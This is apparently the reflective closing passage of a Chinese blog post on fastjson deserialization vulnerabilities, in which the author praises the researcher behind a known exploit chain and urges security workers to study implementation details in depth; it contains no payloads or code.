这里我们首先可以看到，在 fastjson 实现序列化和反序列化的种种功能时，具体实现并不是完全按照标准，而是使用了很多奇怪的想法来实现，导致使用奇奇怪怪的 json 喂给 fastjson 去反序列化可以出现难以预期的结果，也就是在安全研究人员眼里所谓的特性。

这条链不是我挖的，能挖出这条利用链的人员实在是强，他一定对 fastjson 的几乎各个细节的实现方式都很了解，才能组合出如此美丽的 payload。这才是真正的踏踏实实的安全研究，而不是功利性的，为了给公司吹水、包装产品而做的伪工作，膜拜了，不知道我什么时候能到这种水平。

而在如此多的特性下，一定还有更多的调用链被挖掘出来。

网上 fastjson 漏洞调试的文章很多，太多了，包括我自己也写了一篇，但是都真的写明白了吗？都真的理解了吗？并不尽然，已知的漏洞调用流程可能多多少少都清楚，但是技术细节究竟是怎么实现的？实现的有什么问题？安全上能带来什么？

这些问题可能 95% 的安全从业人员都无法清楚明白的回答，做安全，就应该静下心来看实现，搞研究。学的越多，才发现自己不会的越多，加油吧。
